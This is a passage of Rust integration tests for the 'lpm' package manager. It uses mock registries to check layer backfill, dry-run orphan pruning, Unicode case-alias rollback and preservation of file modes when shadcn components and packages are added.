            Some(2)
        );
        assert_eq!(
            st4["packages"]["pkg3"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
        assert_eq!(
            st4["packages"]["pkg4"]["files"][mp]["layer"].as_u64(),
            Some(4)
        );

        // 3e: u1(Create D), u2(D->A), u3(A->D), p4(D->E@4), u5(E->A), u6(Create D), disk=D.
        let p5 = setup();
        p5.write_file(mp, "// D\n");
        p5.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "u1": make_cr("// D\n", None),
                    "u2": make_ow(&p5, "u2", "// D\n", "// A\n", None),
                    "u3": make_ow(&p5, "u3", "// A\n", "// D\n", None),
                    "p4": make_ow(&p5, "p4", "// D\n", "// E\n", Some(4)),
                    "u5": make_ow(&p5, "u5", "// E\n", "// A\n", None),
                    "u6": make_cr("// D\n", None),
                }
            }))
            .unwrap(),
        );
        lpm(&p5)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st5: serde_json::Value =
            serde_json::from_str(&p5.read_file("lpm-sources.json")).unwrap();
        for pkg in ["u1", "u2", "u3", "p4", "u5", "u6", "@t/top"] {
            assert!(
                st5["packages"][pkg]["files"][mp]["layer"]
                    .as_u64()
                    .is_some()
            );
        }

        // 3f: pa(Create T@1), pb(T->B), pc(EDIT->T@3), disk=T -> pa@1, pb@2, pc@3.
        let p6 = setup();
        p6.write_file(mp, "// T\n");
        p6.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "pa": make_cr("// T\n", Some(1)),
                    "pb": make_ow(&p6, "pb", "// T\n", "// B\n", None),
                    "pc": make_ow(&p6, "pc", "// EDIT\n", "// T\n", Some(3)),
                }
            }))
            .unwrap(),
        );
        lpm(&p6)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st6: serde_json::Value =
            serde_json::from_str(&p6.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st6["packages"]["pa"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
            st6["packages"]["pb"]["files"][mp]["layer"].as_u64(),
            Some(2)
        );
        assert_eq!(
            st6["packages"]["pc"]["files"][mp]["layer"].as_u64(),
            Some(3)
        );
    }

    // Part 4: Performance guard — 1,000 consecutive pinned seams each with its own
    // disjoint 2-edge unlayered cycle must NOT rebuild SCCs per seam (< 3s in debug).
    {
        let p = setup();
        p.write_file(mp, "// EDITED\n");
        let mut pkgs = serde_json::Map::new();
        let n = 1_000usize;
        for i in 0..n {
            let d_prev = digest_of(&format!("// F{i}\n"));
            let d_cur = digest_of(&format!("// F{}\n", i + 1));
            let d_mid = digest_of(&format!("// C{i}\n"));
            pkgs.insert(
                format!("pin-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": d_cur,
                        "action": "overwrite",
                        "originalDigest": d_prev,
                        "layer": (3 * i + 1) as u64
                    }}
                }),
            );
            pkgs.insert(
                format!("cyc-a-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": d_mid,
                        "action": "overwrite",
                        "originalDigest": d_cur,
                    }}
                }),
            );
            pkgs.insert(
                format!("cyc-b-{i:04}"),
                json!({
                    "version": "1.0.0",
                    "files": { mp: {
                        "source": "shared.tsx",
                        "digest": d_cur,
                        "action": "overwrite",
                        "originalDigest": d_mid,
                    }}
                }),
            );
        }
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string(&json!({ "schemaVersion": 4, "packages": pkgs })).unwrap(),
        );
        let start = std::time::Instant::now();
        lpm(&p)
            .args([
                "add",
                "@t/top",
                "--force",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let elapsed = start.elapsed();
        assert!(
            elapsed < std::time::Duration::from_secs(3),
            "1,000-seam disjoint-SCC backfill took {elapsed:?}"
        );
    }

    // Part 5: Mixed dry-run orphan pruning parity (dead dep absent from package.json,
    // mismatched dep spec/section, corrupt orphan backup, sensitive-root rejection)
    // and failed case-alias rollback with non-0644 file mode.
    {
        let lpm_mock = MockRegistry::start().await;
        let t2 = crate::support::mock_registry::make_tarball_with_files(
            "native-b",
            "2.0.0",
            &[
                (
                    "lpm.config.json",
                    br#"{"ecosystem":"js","files":[{"src":"shared.tsx"}]}"#,
                ),
                ("shared.tsx", b"// NAT2\n"),
            ],
        );
        let t3 = crate::support::mock_registry::make_tarball_with_files(
            "native-b",
            "3.0.0",
            &[
                (
                    "lpm.config.json",
                    br#"{"ecosystem":"js","files":[{"src":"other-n.tsx"}]}"#,
                ),
                ("other-n.tsx", b"// OTHER-N\n"),
            ],
        );
        lpm_mock
            .with_package_metadata_and_tarballs(
                "native-b",
                json!({
                    "name": "native-b",
                    "dist-tags": { "latest": "3.0.0" },
                    "versions": {
                        "2.0.0": {
                            "name": "native-b",
                            "version": "2.0.0",
                            "dist": {
                                "tarball": lpm_mock.tarball_url("native-b", "2.0.0"),
                                "integrity": crate::support::mock_registry::compute_integrity(&t2)
                            }
                        },
                        "3.0.0": {
                            "name": "native-b",
                            "version": "3.0.0",
                            "dist": {
                                "tarball": lpm_mock.tarball_url("native-b", "3.0.0"),
                                "integrity": crate::support::mock_registry::compute_integrity(&t3)
                            }
                        }
                    }
                }),
                &[("2.0.0", t2), ("3.0.0", t3)],
            )
            .await;

        let parent_rec = json!({
            "version": "sha256-old",
            "source": {
                "kind": "shadcn",
                "url": format!("{}/r/s-parent-drop.json", shadcn_server.uri()),
                "itemDigest": "sha256-old",
                "itemName": "s-parent-drop"
            },
            "files": {}
        });

        // 5a: Orphan has `inserted: true` dep absent from `package.json` -> dry-run
        // prunes orphan and predicts `remove` (matching real delivery).
        {
            let p = setup();
            p.write_file(mp, "// V1\n");
            let mut orphan = make_cr("// V1\n", Some(1));
            orphan["source"] = json!({
                "kind": "shadcn",
                "url": format!("{}/r/orphan.json", shadcn_server.uri()),
                "itemDigest": "sha256-old",
                "itemName": "orphan"
            });
            orphan["transitive"] = json!(true);
            orphan["requiredBy"] = json!(["@t/s-parent-drop"]);
            orphan["dependencies"] = json!({
                "clsx": { "spec": "^2.0.0", "section": "dependencies", "inserted": true }
            });
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-parent-drop": parent_rec,
                        "@t/orphan": orphan,
                        "native-b": make_cr("// V1\n", Some(1)),
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-parent-drop",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert_eq!(j["items"][1]["stale_files"][0]["action"], "remove");
        }

        // 5b: Orphan has `inserted: true` dep still in `package.json` while survivor
        // records a different spec/section -> dry-run keeps orphan (`preserve`).
        {
            let p = TempProject::empty(
                r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^1.0.0"},"devDependencies":{"clsx":"^2.0.0"}}"#,
            );
            write_shadcn_project_configs(
                &p,
                json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
            );
            p.write_file(mp, "// V1\n");
            let mut orphan = make_cr("// V1\n", Some(1));
            orphan["source"] = json!({
                "kind": "shadcn",
                "url": format!("{}/r/orphan.json", shadcn_server.uri()),
                "itemDigest": "sha256-old",
                "itemName": "orphan"
            });
            orphan["transitive"] = json!(true);
            orphan["requiredBy"] = json!(["@t/s-parent-drop"]);
            orphan["dependencies"] = json!({
                "clsx": { "spec": "^1.0.0", "section": "dependencies", "inserted": true }
            });
            let mut nat = make_cr("// V1\n", Some(1));
            nat["dependencies"] = json!({
                "clsx": { "spec": "^2.0.0", "section": "devDependencies", "inserted": false }
            });
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-parent-drop": parent_rec,
                        "@t/orphan": orphan,
                        "native-b": nat,
                    }
                }))
                .unwrap(),
            );
            let dry = crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-parent-drop",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-skills",
                ])
                .output()
                .unwrap();
            assert!(dry.status.success());
            let j: serde_json::Value = serde_json::from_slice(&dry.stdout).unwrap();
            assert_eq!(j["items"][1]["stale_files"][0]["action"], "preserve");
        }

        // 5c: Corrupt orphan backup fails in `--dry-run` just like real delivery.
        {
            let p = setup();
            p.write_file(mp, "// V1\n");
            let mut orphan = make_ow(&p, "@t/orphan", "// U\n", "// V1\n", Some(1));
            p.write_file(&backup_rel("@t/orphan", mp), "// TAMPERED\n");
            orphan["source"] = json!({
                "kind": "shadcn",
                "url": format!("{}/r/orphan.json", shadcn_server.uri()),
                "itemDigest": "sha256-old",
                "itemName": "orphan"
            });
            orphan["transitive"] = json!(true);
            orphan["requiredBy"] = json!(["@t/s-parent-drop"]);
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-parent-drop": parent_rec,
                        "@t/orphan": orphan,
                        "native-b": make_cr("// V1\n", Some(1)),
                    }
                }))
                .unwrap(),
            );
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-parent-drop",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
        }

        // 5d: Mixed `--dry-run` rejects sensitive-root stale removal after orphan pruning.
        {
            let p = setup();
            p.write_file("next.config.ts", "export default {};\n");
            let d_next = digest_of("export default {};\n");
            p.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/s-parent-drop": parent_rec,
                        "@t/orphan": {
                            "version": "sha256-old",
                            "source": {
                                "kind": "shadcn",
                                "url": format!("{}/r/orphan.json", shadcn_server.uri()),
                                "itemDigest": "sha256-old",
                                "itemName": "orphan"
                            },
                            "transitive": true,
                            "requiredBy": ["@t/s-parent-drop"],
                            "files": {
                                "next.config.ts": {
                                    "source": "next.config.ts",
                                    "digest": d_next,
                                    "action": "create",
                                    "layer": 1
                                }
                            }
                        },
                        "native-b": {
                            "version": "2.0.0",
                            "files": {
                                "next.config.ts": {
                                    "source": "next.config.ts",
                                    "digest": d_next,
                                    "action": "create",
                                    "layer": 1
                                }
                            }
                        }
                    }
                }))
                .unwrap(),
            );
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/s-parent-drop",
                    "native-b@3.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
        }

        // 5e: Failed mixed case-alias batch with mode `0600` rolls back cleanly to
        // original bytes + `0600` mode without wedging `.lpm/install-recovery`.
        {
            let p = setup();
            p.write_file(mp, "// USER-ORIG-600\n");
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;
                std::fs::set_permissions(p.path().join(mp), std::fs::Permissions::from_mode(0o600))
                    .unwrap();
            }
            crate::support::lpm_with_registry(&p, &lpm_mock.url())
                .args([
                    "add",
                    "@t/top-upper",
                    "native-b@2.0.0",
                    "nonexistent-pkg@1.0.0",
                    "--path",
                    "src/components/ui",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
            assert_eq!(p.read_file(mp), "// USER-ORIG-600\n");
            #[cfg(unix)]
            {
                use std::os::unix::fs::PermissionsExt as _;
                let mode = std::fs::metadata(p.path().join(mp))
                    .unwrap()
                    .permissions()
                    .mode()
                    & 0o777;
                assert_eq!(mode, 0o600);
            }
            assert!(!p.file_exists(".lpm/install-recovery"));
            assert!(!p.file_exists("lpm-sources.json"));
        }
    }
}

#[tokio::test]
async fn shadcn_unicode_aliases_parent_may_restore_orphan_dep_sections_and_backfill_modes() {
    use wiremock::matchers::{method, path};
    use wiremock::{Mock, MockServer, ResponseTemplate};

    let shadcn_server = MockServer::start().await;
    let lpm_mock = MockRegistry::start().await;

    for (route, body) in [
        (
            "/r/top.json",
            json!({
                "name": "top",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// TOP\n"}]
            }),
        ),
        (
            "/r/eszett-upper.json",
            json!({
                "name": "eszett-upper",
                "type": "registry:ui",
                "files": [{"path": "ui/\u{1E9E}.tsx", "type": "registry:ui", "content": "// UPPER-SZ\n"}]
            }),
        ),
        (
            "/r/dotless-i.json",
            json!({
                "name": "dotless-i",
                "type": "registry:ui",
                "files": [{"path": "ui/\u{0131}.tsx", "type": "registry:ui", "content": "// DOTLESS\n"}]
            }),
        ),
        (
            "/r/drop-parent.json",
            json!({
                "name": "drop-parent",
                "type": "registry:ui",
                "files": [{"path": "ui/other.tsx", "type": "registry:ui", "content": "// OTHER\n"}]
            }),
        ),
        (
            "/r/parent-wants-dev.json",
            json!({
                "name": "parent-wants-dev",
                "type": "registry:ui",
                "devDependencies": ["clsx"],
                "files": [{"path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n"}]
            }),
        ),
        (
            "/r/parent-wants-rt.json",
            json!({
                "name": "parent-wants-rt",
                "type": "registry:ui",
                "dependencies": ["clsx"],
                "files": [{"path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n"}]
            }),
        ),
        (
            "/r/parent-no-deps.json",
            json!({
                "name": "parent-no-deps",
                "type": "registry:ui",
                "files": [{"path": "ui/parent.tsx", "type": "registry:ui", "content": "// PARENT\n"}]
            }),
        ),
        (
            "/r/orphan-only.json",
            json!({
                "name": "orphan-only",
                "type": "registry:ui",
                "files": [{"path": "ui/shared.tsx", "type": "registry:ui", "content": "// SHARED\n"}]
            }),
        ),
    ] {
        Mock::given(method("GET"))
            .and(path(route))
            .respond_with(ResponseTemplate::new(200).set_body_json(body))
            .mount(&shadcn_server)
            .await;
    }

    for (name, ver, dest, body) in [
        ("native-sz-lower", "1.0.0", "\u{00DF}.tsx", "// LOWER-SZ\n"),
        ("native-ascii-i", "1.0.0", "I.tsx", "// ASCII-I\n"),
        ("native-b", "2.0.0", "other.tsx", "// B-OTHER\n"),
        ("native-alpha", "2.0.0", "alpha-new.tsx", "// A2\n"),
        ("native-zebra", "2.0.0", "zebra-new.tsx", "// Z2\n"),
        ("native-ui-file", "1.0.0", "ui", "// FILE-AT-UI\n"),
    ] {
        let cfg = serde_json::to_vec(&json!({
            "ecosystem": "js",
            "files": [{"src": dest}]
        }))
        .unwrap();
        let tgz = crate::support::mock_registry::make_tarball_with_files(
            name,
            ver,
            &[("lpm.config.json", &cfg), (dest, body.as_bytes())],
        );
        lpm_mock
            .with_package_metadata_and_tarballs(
                name,
                json!({
                    "name": name,
                    "dist-tags": {"latest": ver},
                    "versions": {
                        ver: {
                            "name": name,
                            "version": ver,
                            "dist": {
                                "tarball": lpm_mock.tarball_url(name, ver),
                                "integrity": crate::support::mock_registry::compute_integrity(&tgz)
                            }
                        }
                    }
                }),
                &[(ver, tgz)],
            )
            .await;
    }

    let setup = || {
        let p = TempProject::empty(r#"{"name":"app","version":"1.0.0","dependencies":{}}"#);
        write_shadcn_project_configs(
            &p,
            json!({ "@t": format!("{}/r/{{name}}.json", shadcn_server.uri()) }),
        );
        p
    };

    let mp = "src/components/ui/shared.tsx";
    let sha = |body: &str| {
        use sha2::{Digest as _, Sha256};
        format!("sha256-{}", hex::encode(Sha256::digest(body.as_bytes())))
    };
    let backup_rel = |pkg: &str, rel: &str| -> String {
        use sha2::{Digest as _, Sha256};
        let mut h = Sha256::new();
        h.update(pkg.as_bytes());
        h.update(b"\0");
        h.update(rel.as_bytes());
        format!(
            ".lpm/added-source-backups/{}.bak",
            hex::encode(h.finalize())
        )
    };
    let make_ow_mode =
        |p: &TempProject, pkg: &str, bak: &str, inst: &str, layer: Option<u64>, mode: u32| {
            let bak_rel = backup_rel(pkg, mp);
            p.write_file(&bak_rel, bak);
            let mut f = json!({
                "source": "shared.tsx",
                "digest": sha(inst),
                "action": "overwrite",
                "originalDigest": sha(bak),
                "originalMode": mode,
            });
            if let Some(l) = layer {
                f["layer"] = json!(l);
            }
            json!({
                "version": "1.0.0",
                "files": { mp: f }
            })
        };
    let make_cr = |inst: &str, layer: Option<u64>| {
        let mut f = json!({
            "source": "shared.tsx",
            "digest": sha(inst),
            "action": "create",
        });
        if let Some(l) = layer {
            f["layer"] = json!(l);
        }
        json!({
            "version": "1.0.0",
            "files": { mp: f }
        })
    };

    // Part 1: Unicode aliases (`ẞ`/`ß` coalesce; distinct `ı`/`I` stay separate).
    #[cfg(target_os = "macos")]
    {
        let probe = setup();
        if lpm_common::project_git::directory_ignores_case(probe.path()) {
            // 1a: `ẞ.tsx` + `ß.tsx` over `0600` file — valid batch succeeds AND
            // failed batch rolls back cleanly to `0600` without wedging recovery.
            let p_ok = setup();
            let sz_path = "src/components/ui/\u{00DF}.tsx";
            p_ok.write_file(sz_path, "// ORIG-SZ\n");
            {
                use std::os::unix::fs::PermissionsExt as _;
                std::fs::set_permissions(
                    p_ok.path().join(sz_path),
                    std::fs::Permissions::from_mode(0o600),
                )
                .unwrap();
            }
            crate::support::lpm_with_registry(&p_ok, &lpm_mock.url())
                .args([
                    "add",
                    "@t/eszett-upper",
                    "native-sz-lower@1.0.0",
                    "--path",
                    "src/components/ui",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            assert!(!p_ok.file_exists(".lpm/install-recovery"));

            let p_fail = setup();
            p_fail.write_file(sz_path, "// ORIG-SZ-600\n");
            {
                use std::os::unix::fs::PermissionsExt as _;
                std::fs::set_permissions(
                    p_fail.path().join(sz_path),
                    std::fs::Permissions::from_mode(0o600),
                )
                .unwrap();
            }
            crate::support::lpm_with_registry(&p_fail, &lpm_mock.url())
                .args([
                    "add",
                    "@t/eszett-upper",
                    "native-sz-lower@1.0.0",
                    "nonexistent-pkg@1.0.0",
                    "--path",
                    "src/components/ui",
                    "--force",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
            assert_eq!(p_fail.read_file(sz_path), "// ORIG-SZ-600\n");
            {
                use std::os::unix::fs::PermissionsExt as _;
                assert_eq!(
                    std::fs::metadata(p_fail.path().join(sz_path))
                        .unwrap()
                        .permissions()
                        .mode()
                        & 0o777,
                    0o600
                );
            }
            assert!(!p_fail.file_exists(".lpm/install-recovery"));

            // 1b: Distinct `ı.tsx` and `I.tsx` both install cleanly and both roll
            // back cleanly on failure with zero leaked files.
            let p_di_ok = setup();
            crate::support::lpm_with_registry(&p_di_ok, &lpm_mock.url())
                .args([
                    "add",
                    "@t/dotless-i",
                    "native-ascii-i@1.0.0",
                    "--path",
                    "src/components/ui",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .success();
            assert_eq!(
                p_di_ok.read_file("src/components/ui/\u{0131}.tsx"),
                "// DOTLESS\n"
            );
            assert_eq!(p_di_ok.read_file("src/components/ui/I.tsx"), "// ASCII-I\n");

            let p_di_fail = setup();
            crate::support::lpm_with_registry(&p_di_fail, &lpm_mock.url())
                .args([
                    "add",
                    "@t/dotless-i",
                    "native-ascii-i@1.0.0",
                    "nonexistent-pkg@1.0.0",
                    "--path",
                    "src/components/ui",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
            assert!(!p_di_fail.file_exists("src/components/ui/\u{0131}.tsx"));
            assert!(!p_di_fail.file_exists("src/components/ui/I.tsx"));
            assert!(!p_di_fail.file_exists(".lpm/install-recovery"));

            // Part 2: Parent-directory case alias in tracked state (`src/components/UI/shared.tsx`)
            // rolls back cleanly preserving `0600` without bypassing `may_restore`.
            let p_parent = setup();
            p_parent.write_file(mp, "// PARENT-ALIAS-600\n");
            {
                use std::os::unix::fs::PermissionsExt as _;
                std::fs::set_permissions(
                    p_parent.path().join(mp),
                    std::fs::Permissions::from_mode(0o600),
                )
                .unwrap();
            }
            p_parent.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        "@t/drop-parent": {
                            "version": "old",
                            "source": {
                                "kind": "shadcn",
                                "url": format!("{}/r/drop-parent.json", shadcn_server.uri()),
                                "itemDigest": "old",
                                "itemName": "drop-parent"
                            },
                            "files": {
                                "src/components/UI/shared.tsx": {
                                    "digest": sha("// PARENT-ALIAS-600\n"),
                                    "action": "create",
                                    "layer": 1
                                }
                            }
                        }
                    }
                }))
                .unwrap(),
            );
            crate::support::lpm_with_registry(&p_parent, &lpm_mock.url())
                .args([
                    "add",
                    "@t/drop-parent",
                    "nonexistent-pkg@1.0.0",
                    "--yes",
                    "--no-install-deps",
                    "--no-skills",
                ])
                .assert()
                .failure();
            assert_eq!(p_parent.read_file(mp), "// PARENT-ALIAS-600\n");
            {
                use std::os::unix::fs::PermissionsExt as _;
                assert_eq!(
                    std::fs::metadata(p_parent.path().join(mp))
                        .unwrap()
                        .permissions()
                        .mode()
                        & 0o777,
                    0o600
                );
            }
            assert!(!p_parent.file_exists(".lpm/install-recovery"));
        }
    }

    // Part 3: Dry-run orphan pruning parity (persisted empty spec, cross-section
    // dep promotion/retention, and `created_directories` physical co-owner transfer).
    {
        // 3a: Persisted empty-spec native dep must NOT satisfy orphan's inserted `^1.0.0`.
        let p = setup();
        p.write_file(
            "package.json",
            r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^1.0.0"}}"#,
        );
        p.write_file(mp, "// SHARED\n");
        p.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/parent-no-deps": {
                        "version": "old",
                        "source": {"kind":"shadcn","url":format!("{}/r/parent-no-deps.json", shadcn_server.uri()),"itemDigest":"old","itemName":"parent-no-deps"},
                        "files": {}
                    },
                    "@t/orphan-only": {
                        "version": "old",
                        "transitive": true,
                        "requiredBy": ["@t/parent-no-deps"],
                        "source": {"kind":"shadcn","url":format!("{}/r/orphan-only.json", shadcn_server.uri()),"itemDigest":"old","itemName":"orphan-only"},
                        "dependencies": {"clsx": {"spec": "^1.0.0", "section": "dependencies", "inserted": true}},
                        "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                    },
                    "native-b": {
                        "version": "1.0.0",
                        "dependencies": {"clsx": {"spec": "", "section": "dependencies", "inserted": false}},
                        "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                    }
                }
            }))
            .unwrap(),
        );
        let dry_out = crate::support::lpm_with_registry(&p, &lpm_mock.url())
            .args([
                "add",
                "@t/parent-no-deps",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--dry-run",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let dry_json: serde_json::Value = serde_json::from_slice(&dry_out).unwrap();
        assert_eq!(
            dry_json["items"][1]["stale_files"][0]["action"].as_str(),
            Some("preserve")
        );
        let real_out = crate::support::lpm_with_registry(&p, &lpm_mock.url())
            .args([
                "add",
                "@t/parent-no-deps",
                "native-b@2.0.0",
                "--path",
                "src/components/ui",
                "--json",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success()
            .get_output()
            .stdout
            .clone();
        let real_json: serde_json::Value = serde_json::from_slice(&real_out).unwrap();
        assert_eq!(
            real_json["items"][1]["stale_files"][0]["action"].as_str(),
            Some("preserve")
        );
        assert!(p.file_exists(mp));

        // 3b: Cross-section dep parity: orphan owns `clsx` in `dependencies` and
        // parent declares `devDependencies: ["clsx"]`; mirror: orphan owns `clsx`
        // in `devDependencies` and parent declares `dependencies: ["clsx"]`.
        for (orphan_sec, pkg_json, parent_item) in [
            (
                "dependencies",
                r#"{"name":"app","version":"1.0.0","dependencies":{"clsx":"^2.0.0"}}"#,
                "@t/parent-wants-dev",
            ),
            (
                "devDependencies",
                r#"{"name":"app","version":"1.0.0","devDependencies":{"clsx":"^2.0.0"}}"#,
                "@t/parent-wants-rt",
            ),
        ] {
            let p_sec = setup();
            p_sec.write_file("package.json", pkg_json);
            p_sec.write_file(mp, "// SHARED\n");
            let parent_name = parent_item.trim_start_matches("@t/");
            p_sec.write_file(
                "lpm-sources.json",
                &serde_json::to_string_pretty(&json!({
                    "schemaVersion": 4,
                    "packages": {
                        parent_item: {
                            "version": "old",
                            "source": {"kind":"shadcn","url":format!("{}/r/{parent_name}.json", shadcn_server.uri()),"itemDigest":"old","itemName":parent_name},
                            "files": {}
                        },
                        "@t/orphan-only": {
                            "version": "old",
                            "transitive": true,
                            "requiredBy": [parent_item],
                            "source": {"kind":"shadcn","url":format!("{}/r/orphan-only.json", shadcn_server.uri()),"itemDigest":"old","itemName":"orphan-only"},
                            "dependencies": {"clsx": {"spec": "^2.0.0", "section": orphan_sec, "inserted": true}},
                            "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                        },
                        "native-b": {
                            "version": "1.0.0",
                            "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                        }
                    }
                }))
                .unwrap(),
            );
            let dry_sec = crate::support::lpm_with_registry(&p_sec, &lpm_mock.url())
                .args([
                    "add",
                    parent_item,
                    "native-b@2.0.0",
                    "--path",
                    "src/components/ui",
                    "--dry-run",
                    "--json",
                    "--yes",
                    "--no-skills",
                ])
                .assert()
                .success()
                .get_output()
                .stdout
                .clone();
            let dry_sec_json: serde_json::Value = serde_json::from_slice(&dry_sec).unwrap();
            assert_eq!(
                dry_sec_json["items"][1]["stale_files"][0]["action"].as_str(),
                Some("remove"),
                "dry-run must agree with real delivery for cross-section dep ({orphan_sec})"
            );
        }

        // 3c: Dry-run orphan `created_directories` inheritance goes to physical
        // co-owner `native-zebra`, NOT unrelated alphabetically-earlier `native-alpha`.
        let p_dir = setup();
        p_dir.write_file(mp, "// SHARED\n");
        p_dir.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "@t/parent-no-deps": {
                        "version": "old",
                        "source": {"kind":"shadcn","url":format!("{}/r/parent-no-deps.json", shadcn_server.uri()),"itemDigest":"old","itemName":"parent-no-deps"},
                        "files": {}
                    },
                    "@t/orphan-only": {
                        "version": "old",
                        "transitive": true,
                        "requiredBy": ["@t/parent-no-deps"],
                        "source": {"kind":"shadcn","url":format!("{}/r/orphan-only.json", shadcn_server.uri()),"itemDigest":"old","itemName":"orphan-only"},
                        "createdDirectories": ["src/components/ui"],
                        "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                    },
                    "native-alpha": {
                        "version": "1.0.0",
                        "files": {"src/components/ui/unrelated.tsx": {"digest": sha("// U\n"), "action": "create", "layer": 1}}
                    },
                    "native-zebra": {
                        "version": "1.0.0",
                        "files": {mp: {"digest": sha("// SHARED\n"), "action": "create", "layer": 1}}
                    }
                }
            }))
            .unwrap(),
        );
        crate::support::lpm_with_registry(&p_dir, &lpm_mock.url())
            .args([
                "add",
                "@t/parent-no-deps",
                "native-alpha@2.0.0",
                "native-zebra@2.0.0",
                "native-ui-file@1.0.0",
                "--path",
                "src/components",
                "--dry-run",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        crate::support::lpm_with_registry(&p_dir, &lpm_mock.url())
            .args([
                "add",
                "@t/parent-no-deps",
                "native-alpha@2.0.0",
                "native-zebra@2.0.0",
                "native-ui-file@1.0.0",
                "--path",
                "src/components",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
    }

    // Part 4: Backfill correctness & perf (0600 parallel edges, competing Pass 1
    // gaps, 3-hop live tail, pinned self-overwrite 0600 splice, and O(V+E) scale).
    {
        // 4a: Parallel `B->A` edges with `a` at mode `0600`: `a` lands at layer 1,
        // and removing all owners restores `// B\n` with mode `0600`.
        let p_mode = setup();
        p_mode.write_file(mp, "// A\n");
        p_mode.write_file(
            "lpm-sources.json",
            &serde_json::to_string_pretty(&json!({
                "schemaVersion": 4,
                "packages": {
                    "a": make_ow_mode(&p_mode, "a", "// B\n", "// A\n", None, 0o600),
                    "b": make_ow_mode(&p_mode, "b", "// B\n", "// A\n", None, 0o644),
                    "c": make_ow_mode(&p_mode, "c", "// A\n", "// B\n", None, 0o644),
                    "d": make_ow_mode(&p_mode, "d", "// A\n", "// B\n", Some(4), 0o644),
                    "e": make_ow_mode(&p_mode, "e", "// B\n", "// A\n", None, 0o644),
                }
            }))
            .unwrap(),
        );
        lpm(&p_mode)
            .args([
                "add",
                "@t/top",
                "--force",
                "--yes",
                "--no-install-deps",
                "--no-skills",
            ])
            .assert()
            .success();
        let st_mode: serde_json::Value =
            serde_json::from_str(&p_mode.read_file("lpm-sources.json")).unwrap();
        assert_eq!(
            st_mode["packages"]["a"]["files"][mp]["layer"].as_u64(),
            Some(1)
        );
        assert_eq!(
